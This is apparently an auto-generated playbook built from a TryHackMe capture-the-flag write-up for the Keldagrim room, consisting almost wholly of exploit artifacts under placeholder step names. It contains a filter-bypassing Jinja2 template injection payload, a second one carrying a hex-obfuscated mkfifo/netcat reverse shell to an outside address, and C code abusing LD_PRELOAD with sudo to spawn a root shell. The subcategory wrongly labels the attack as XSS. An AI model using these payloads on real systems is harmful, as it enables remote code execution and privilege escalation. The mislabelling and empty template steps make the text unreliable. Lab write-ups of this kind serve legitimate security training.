# Keldagrim

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6178047FA8ABF8BF`
> Repository: ChrisPritchard/ctf-writeups
> Original path: tryhackme-rooms/keldagrim.md
> Source: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-rooms/keldagrim.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Public tryhackme write-up for Keldagrim.

## Concept

Public tryhackme write-up for Keldagrim.

## Objective

Reproduce the documented solution for Keldagrim and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

nmap, netcat, python, cyberchef

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
/{{request|attr('application')|attr('\x5f\x5fglobals\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fbuiltins\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fimport\x5f\x5f')('os')|attr('popen')('id')|attr('read')()}}

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
/{{request|attr('application')|attr('\x5f\x5fglobals\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fbuiltins\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fimport\x5f\x5f')('os')|attr('popen')('\x72\x6d\x20\x2f\x74\x6d\x70\x2f\x66\x3b\x6d\x6b\x66\x69\x66\x6f\x20\x2f\x74\x6d\x70\x2f\x66\x3b\x63\x61\x74\x20\x2f\x74\x6d\x70\x2f\x66\x7c\x2f\x62\x69\x6e\x2f\x73\x68\x20\x2d\x69\x20\x32\x3e\x26\x31\x7c\x6e\x63\x20\x31\x30\x2e\x31\x30\x2e\x31\x37\x36\x2e\x36\x31\x20\x34\x34\x34\x34\x20\x3e\x2f\x74\x6d\x70\x2f\x66')|attr('read')()}}

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
Matching Defaults entries for jed on keldagrim:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, env_keep+=LD_PRELOAD

User jed may run the following commands on keldagrim:
    (ALL : ALL) NOPASSWD: /bin/ps

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```c
#include 
#include 
#include 
void _init() {
unsetenv("LD_PRELOAD");
setgid(0);
setuid(0);
system("/bin/sh");
}
```

## Source

- Repository: `ChrisPritchard/ctf-writeups`
- Path: `tryhackme-rooms/keldagrim.md`
- Commit: `44f7d6b618d32e84c253de469c92d5eaefad8602`
- URL: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-rooms/keldagrim.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
